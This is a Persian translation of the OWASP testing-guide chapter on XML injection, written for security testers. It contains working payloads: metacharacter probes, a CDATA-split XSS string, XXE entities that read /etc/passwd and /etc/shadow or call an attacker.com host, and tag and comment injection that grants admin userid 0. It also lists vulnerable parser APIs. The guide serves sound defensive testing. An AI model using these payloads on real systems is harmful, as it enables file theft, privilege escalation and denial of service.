# آزمایش تزریق XML

*Testing for XML Injection*

|شناسه          |
|------------|
|WSTG-INPV-07|

## خلاصه

در آزمایش تزریق XML تلاش می‌شود یک سند XML به برنامه تزریق شود. اگر تجزیه‌گر XML نتواند داده‌ها را متناسب با بستر (context) آن‌ها اعتبارسنجی کند، نتیجه آزمایش مثبت خواهد بود.

این بخش مثال‌های عملی تزریق XML را شرح می‌دهد. نخست، یک ارتباط مبتنی بر XML تعریف و اصول کار آن توضیح داده می‌شود. سپس با روش کشف (discovery) آشنا می‌شویم که در آن می‌کوشیم فرا‌نویسه‌های XML (metacharacters) را وارد کنیم. وقتی گام اول انجام شد، آزمایش‌کننده اطلاعاتی درباره ساختار XML دارد و در نتیجه می‌تواند داده‌ها و تگ‌های XML را تزریق کند (تزریق تگ).

## اهداف آزمایش

- نقاط تزریق XML را شناسایی کنید.
- انواع بهره‌برداری‌هایی را که می‌توان به‌دست آورد و شدت آن‌ها را ارزیابی کنید.

## روش انجام آزمایش

فرض کنید برنامه وب برای ثبت‌نام کاربر از یک ارتباط مبتنی بر XML استفاده می‌کند. این کار با ساختن و افزودن یک گره (node) جدید `user>` در یک فایل `xmlDb` انجام می‌شود.

فرض کنید فایل xmlDB به شکل زیر است:

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
<users>
    <user>
        <username>gandalf</username>
        <password>!c3</password>
        <userid>0</userid>
        <mail>gandalf@middleearth.com</mail>
    </user>
    <user>
        <username>Stefan0</username>
        <password>w1s3c</password>
        <userid>500</userid>
        <mail>Stefan0@whysec.hmm</mail>
    </user>
</users>
```

وقتی کاربر با پر کردن یک فرم HTML ثبت‌نام می‌کند، برنامه داده‌های او را در یک درخواست استاندارد دریافت می‌کند که برای سادگی فرض می‌شود درخواست `GET` است.

برای مثال، مقادیر زیر:

```txt
Username: tony
Password: Un6R34kb!e
E-mail: s4tan@hell.com
```

درخواست زیر ساخته می‌شود:

`http://www.example.com/addUser.php?username=tony&password=Un6R34kb!e&email=s4tan@hell.com`

سپس برنامه گره زیر را می‌سازد:

```xml
<user>
    <username>tony</username>
    <password>Un6R34kb!e</password>
    <userid>500</userid>
    <mail>s4tan@hell.com</mail>
</user>
```

که به xmlDB افزوده خواهد شد:

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
<users>
    <user>
        <username>gandalf</username>
        <password>!c3</password>
        <userid>0</userid>
        <mail>gandalf@middleearth.com</mail>
    </user>
    <user>
        <username>Stefan0</username>
        <password>w1s3c</password>
        <userid>500</userid>
        <mail>Stefan0@whysec.hmm</mail>
    </user>
    <user>
    <username>tony</username>
    <password>Un6R34kb!e</password>
    <userid>500</userid>
    <mail>s4tan@hell.com</mail>
    </user>
</users>
```

### کشف (Discovery)

نخستین گام برای آزمایش برنامه از نظر آسیب‌پذیری تزریق XML این است که فرا‌نویسه‌های XML را وارد کنید.

فرا‌نویسه‌های XML عبارت‌اند از:

- کوتیشن تکی: `'` - وقتی پاک‌سازی نشود، این نویسه هنگام تجزیه XML می‌تواند استثنا ایجاد کند؛ به‌ویژه اگر مقدار تزریق‌شده قرار باشد بخشی از مقدار یک صفت (attribute) در یک تگ باشد.

برای مثال فرض کنید صفتی مثل زیر وجود دارد:

`<node attrib='$inputValue'/>`

پس، اگر:

`inputValue = foo'`

ارسال شود و سپس به‌عنوان مقدار attrib قرار بگیرد:

`<node attrib='foo''/>`

در این صورت سند XML حاصل خوش‌ساخت (well formed) نخواهد بود.

- کوتیشن دوتایی: `"` - این نویسه مثل کوتیشن تکی عمل می‌کند و وقتی می‌توان از آن استفاده کرد که مقدار صفت داخل کوتیشن دوتایی قرار گرفته باشد.

`<node attrib="$inputValue"/>`

پس اگر:

`$inputValue = foo"`

با جایگزینی، نتیجه چنین می‌شود:

`<node attrib="foo""/>`

و سند XML حاصل نامعتبر خواهد بود.

- براکت‌های زاویه‌ای: `>` و `<` - با افزودن یک براکت زاویه‌ای باز یا بسته به ورودی کاربر، مثل زیر:

`Username = foo<`

برنامه یک گره جدید خواهد ساخت:

```xml
<user>
    <username>foo<</username>
    <password>Un6R34kb!e</password>
    <userid>500</userid>
    <mail>s4tan@hell.com</mail>
</user>
```

اما به‌دلیل وجود نویسه `<` باز، سند XML حاصل نامعتبر خواهد بود.

- تگ توضیح (Comment): `<!--/-->` - این دنباله نویسه‌ها آغاز/پایان یک توضیح در نظر گرفته می‌شوند. پس اگر یکی از آن‌ها را در پارامتر Username تزریق کنید:

`Username = foo<!--`

برنامه گره‌ای مانند زیر خواهد ساخت:

```xml
<user>
    <username>foo<!--</username>
    <password>Un6R34kb!e</password>
    <userid>500</userid>
    <mail>s4tan@hell.com</mail>
</user>
```

که یک دنباله XML معتبر نیست.

- امپرسند: `&` - در نحو XML، امپرسند برای نمایش موجودیت‌ها (entities) به کار می‌رود. قالب یک موجودیت `&symbol;` است و هر موجودیت به یک نویسه در مجموعه‌نویسه Unicode نگاشت می‌شود.

برای مثال:

`<tagnode>&lt;</tagnode>`

خوش‌ساخت و معتبر است و نویسه ASCII یعنی `<` را نمایش می‌دهد.

اگر خودِ `&` با `&amp;` کدگذاری نشود، می‌توان از آن برای آزمایش تزریق XML استفاده کرد.

در واقع، اگر ورودی‌ای مانند زیر ارائه شود:

`Username = &foo`

یک گره جدید ساخته خواهد شد:

```xml
<user>
    <username>&foo</username>
    <password>Un6R34kb!e</password>
    <userid>500</userid>
    <mail>s4tan@hell.com</mail>
</user>
```

اما، باز هم سند معتبر نیست: `&foo` با `;` پایان نمی‌یابد و موجودیت `&foo;` تعریف نشده است.

- مرزهای بخش CDATA: `<!\[CDATA\[ / ]]>` - بخش‌های CDATA برای مشخص کردن بلوک‌هایی از متن به کار می‌روند که شامل نویسه‌هایی‌اند که در غیر این صورت به‌عنوان نشانه‌گذاری (markup) تفسیر می‌شدند. به عبارت دیگر، نویسه‌های داخل بخش CDATA توسط تجزیه‌گر XML تجزیه نمی‌شوند.

برای مثال، اگر لازم باشد رشته `<foo>` را داخل یک گره متنی نمایش دهید، می‌توان از یک بخش CDATA استفاده کرد:

```xml
<node>
    <![CDATA[<foo>]]>
</node>
```

تا `<foo>` به‌عنوان نشانه‌گذاری تجزیه نشود و داده نویسه‌ای محسوب شود.

اگر یک گره به شکل زیر ساخته شود:

`<username><![CDATA[<$userName]]></username>`

آزمایش‌کننده می‌تواند رشته پایانی CDATA یعنی `]]>` را تزریق کند تا سند XML نامعتبر شود.

`userName = ]]>`

این به شکل زیر تبدیل خواهد شد:

`<username><![CDATA[]]>]]></username>`

که قطعه XML معتبری نیست.

آزمایش دیگری هم به تگ CDATA مربوط می‌شود. فرض کنید سند XML برای تولید یک صفحه HTML پردازش می‌شود. در این حالت ممکن است مرزهای بخش CDATA به‌سادگی حذف شوند، بی‌آنکه بررسی بیشتری روی محتوای آن‌ها انجام شود. آن‌گاه می‌توان تگ‌های HTML تزریق کرد که در صفحه تولیدشده قرار می‌گیرند و روال‌های پاک‌سازی موجود را کاملاً دور می‌زنند.

یک مثال مشخص را بررسی کنیم. فرض کنید گره‌ای حاوی متنی است که قرار است به کاربر برگردانده شود.

```xml
<html>
    $HTMLCode
</html>
```

سپس، یک مهاجم می‌تواند ورودی زیر را ارائه دهد:

`$HTMLCode = <![CDATA[<]]>script<![CDATA[>]]>alert('xss')<![CDATA[<]]>/script<![CDATA[>]]>`

و این گره را می‌سازد:

```xml
<html>
    <![CDATA[<]]>script<![CDATA[>]]>alert('xss')<![CDATA[<]]>/script<![CDATA[>]]>
</html>
```

در طول پردازش، مرزهای بخش CDATA حذف می‌شوند و کد HTML زیر تولید می‌شود:

```html
<script>
    alert('XSS')
</script>
```

نتیجه این است که برنامه در برابر XSS آسیب‌پذیر است.

موجودیت خارجی (External Entity): مجموعه موجودیت‌های معتبر را می‌توان با تعریف موجودیت‌های جدید گسترش داد. اگر تعریف یک موجودیت یک URI باشد، به آن موجودیت خارجی می‌گویند. مگر اینکه پیکربندی دیگری انجام شده باشد، موجودیت‌های خارجی تجزیه‌گر XML را وادار می‌کنند به منبعی که URI مشخص کرده دسترسی پیدا کند؛ برای مثال فایلی روی ماشین محلی یا روی سامانه‌ای راه دور. همین رفتار، برنامه را در برابر حملات موجودیت خارجی XML (XXE) آسیب‌پذیر می‌کند؛ حملاتی که می‌توان از آن‌ها برای محروم‌سازی از سرویس سامانه محلی، دسترسی غیرمجاز به فایل‌های ماشین محلی، اسکن ماشین‌های راه دور و محروم‌سازی از سرویس سامانه‌های راه دور استفاده کرد.

برای آزمایش آسیب‌پذیری‌های XXE، می‌توان از ورودی زیر استفاده کرد:

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
    <!DOCTYPE foo [ <!ELEMENT foo ANY >
        <!ENTITY xxe SYSTEM "file:///dev/random" >]>
        <foo>&xxe;</foo>
```

این آزمایش ممکن است وب‌سرور (روی سامانه UNIX) را خراب کند، اگر تجزیه‌گر XML تلاش کند موجودیت را با محتوای فایل /dev/random جایگزین کند.

آزمایش‌های مفید دیگر این‌ها هستند:

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
    <!DOCTYPE foo [ <!ELEMENT foo ANY >
        <!ENTITY xxe SYSTEM "file:///etc/passwd" >]><foo>&xxe;</foo>

<?xml version="1.0" encoding="ISO-8859-1"?>
    <!DOCTYPE foo [ <!ELEMENT foo ANY >
        <!ENTITY xxe SYSTEM "file:///etc/shadow" >]><foo>&xxe;</foo>

<?xml version="1.0" encoding="ISO-8859-1"?>
    <!DOCTYPE foo [ <!ELEMENT foo ANY >
        <!ENTITY xxe SYSTEM "file:///c:/boot.ini" >]><foo>&xxe;</foo>

<?xml version="1.0" encoding="ISO-8859-1"?>
    <!DOCTYPE foo [ <!ELEMENT foo ANY >
        <!ENTITY xxe SYSTEM "http://www.attacker.com/text.txt" >]><foo>&xxe;</foo>
```

### تزریق تگ (Tag Injection)

وقتی گام اول تمام شد، آزمایش‌کننده اطلاعاتی درباره ساختار سند XML دارد. آن‌گاه می‌توان داده‌ها و تگ‌های XML را تزریق کرد. در ادامه مثالی می‌بینیم که نشان می‌دهد این کار چطور می‌تواند به حمله افزایش سطح دسترسی منجر شود.

برنامه قبلی را در نظر بگیرید. با وارد کردن مقادیر زیر:

```txt
Username: tony
Password: Un6R34kb!e
E-mail: s4tan@hell.com</mail><userid>0</userid><mail>s4tan@hell.com
```

برنامه یک گره جدید خواهد ساخت و آن را به پایگاه داده XML خواهد افزود:

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
<users>
    <user>
        <username>gandalf</username>
        <password>!c3</password>
        <userid>0</userid>
        <mail>gandalf@middleearth.com</mail>
    </user>
    <user>
        <username>Stefan0</username>
        <password>w1s3c</password>
        <userid>500</userid>
        <mail>Stefan0@whysec.hmm</mail>
    </user>
    <user>
        <username>tony</username>
        <password>Un6R34kb!e</password>
        <userid>500</userid>
        <mail>s4tan@hell.com</mail>
        <userid>0</userid>
        <mail>s4tan@hell.com</mail>
    </user>
</users>
```

فایل XML حاصل خوش‌ساخت است. افزون بر این، برای کاربر tony احتمالاً مقدار مرتبط با تگ userid همان مقداری است که در انتها می‌آید، یعنی 0 (شناسه مدیر). به عبارت دیگر، کاربری با سطح دسترسی مدیر تزریق کرده‌ایم.

تنها مشکل این است که تگ userid در آخرین گره کاربر دو بار ظاهر می‌شود. اغلب اسناد XML با یک طرح‌واره (schema) یا یک DTD همراه‌اند و اگر از آن پیروی نکنند رد می‌شوند.

فرض کنید سند XML توسط DTD زیر مشخص شده است:

```xml
<!DOCTYPE users [
    <!ELEMENT users (user+) >
    <!ELEMENT user (username,password,userid,mail+) >
    <!ELEMENT username (#PCDATA) >
    <!ELEMENT password (#PCDATA) >
    <!ELEMENT userid (#PCDATA) >
    <!ELEMENT mail (#PCDATA) >
]>
```

توجه کنید که گره userid با فراوانی (cardinality) 1 تعریف شده است. در این حالت، حمله‌ای که پیش‌تر نشان دادیم (و حملات ساده دیگر) کار نمی‌کنند، اگر سند XML پیش از هر پردازشی در برابر DTD خودش اعتبارسنجی شود.

با این حال، اگر آزمایش‌کننده مقدار بعضی گره‌های پیش از گره مشکل‌دار (در این مثال userid) را کنترل کند، می‌توان این محدودیت را دور زد. در واقع آزمایش‌کننده می‌تواند با تزریق یک دنباله آغاز/پایان توضیح (comment)، آن گره را به‌صورت توضیح درآورد:

```txt
Username: tony
Password: Un6R34kb!e</password><!--
E-mail: --><userid>0</userid><mail>s4tan@hell.com
```

در این مورد، پایگاه داده XML نهایی به شکل زیر است:

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
<users>
    <user>
        <username>gandalf</username>
        <password>!c3</password>
        <userid>0</userid>
        <mail>gandalf@middleearth.com</mail>
    </user>
    <user>
        <username>Stefan0</username>
        <password>w1s3c</password>
        <userid>500</userid>
        <mail>Stefan0@whysec.hmm</mail>
    </user>
    <user>
        <username>tony</username>
        <password>Un6R34kb!e</password><!--</password>
        <userid>500</userid>
        <mail>--><userid>0</userid><mail>s4tan@hell.com</mail>
    </user>
</users>
```

گره اصلی `userid` به‌صورت توضیح درآمده و فقط گره تزریق‌شده باقی مانده است. سند اکنون با قواعد DTD خودش مطابقت دارد.

## بازبینی کد منبع

APIهای Java زیر اگر درست پیکربندی نشده باشند ممکن است در برابر XXE آسیب‌پذیر باشند.

```text
javax.xml.parsers.DocumentBuilder
javax.xml.parsers.DocumentBuildFactory
org.xml.sax.EntityResolver
org.dom4j.*
javax.xml.parsers.SAXParser
javax.xml.parsers.SAXParserFactory
TransformerFactory
SAXReader
DocumentHelper
SAXBuilder
SAXParserFactory
XMLReaderFactory
XMLInputFactory
SchemaFactory
DocumentBuilderFactoryImpl
SAXTransformerFactory
DocumentBuilderFactoryImpl
XMLReader
Xerces: DOMParser, DOMParserImpl, SAXParser, XMLParser
```

در کد منبع ببینید آیا docType، ‏DTD خارجی و موجودیت‌های پارامتری خارجی ممنوع شده‌اند یا نه.

- [XML External Entity (XXE) Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)

افزون بر این، خواننده فایل‌های اداری (office reader) در Java POI ممکن است در برابر XXE آسیب‌پذیر باشد، اگر نسخه آن کمتر از 3.10.1 باشد.

نسخه کتابخانه POI را می‌توان از نام فایل JAR شناسایی کرد. برای مثال:

- `poi-3.8.jar`
- `poi-ooxml-3.8.jar`

کلیدواژه‌های کد منبع زیر ممکن است برای C کاربرد داشته باشند.

- `libxml2`: `xmlCtxtReadMemory`, `xmlCtxtUseOptions`, `xmlParseInNodeContext`, `xmlReadDoc`, `xmlReadFd`, `xmlReadFile`, `xmlReadIO`, `xmlReadMemory`, `xmlCtxtReadDoc`, `xmlCtxtReadFd`, `xmlCtxtReadFile`, `xmlCtxtReadIO`
- `libxerces-c`: `XercesDOMParser`, `SAXParser`, `SAX2XMLReader`

## ابزارها

- [XML Injection Fuzz Strings (from wfuzz tool)](https://github.com/xmendez/wfuzz/blob/master/wordlist/Injections/XML.txt)

## منابع

- [XML Injection](https://www.whitehatsec.com/glossary/content/xml-injection)
- [Gregory Steuck, "XXE (Xml eXternal Entity) attack"](https://www.securityfocus.com/archive/1/297714)
- [OWASP XXE Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)
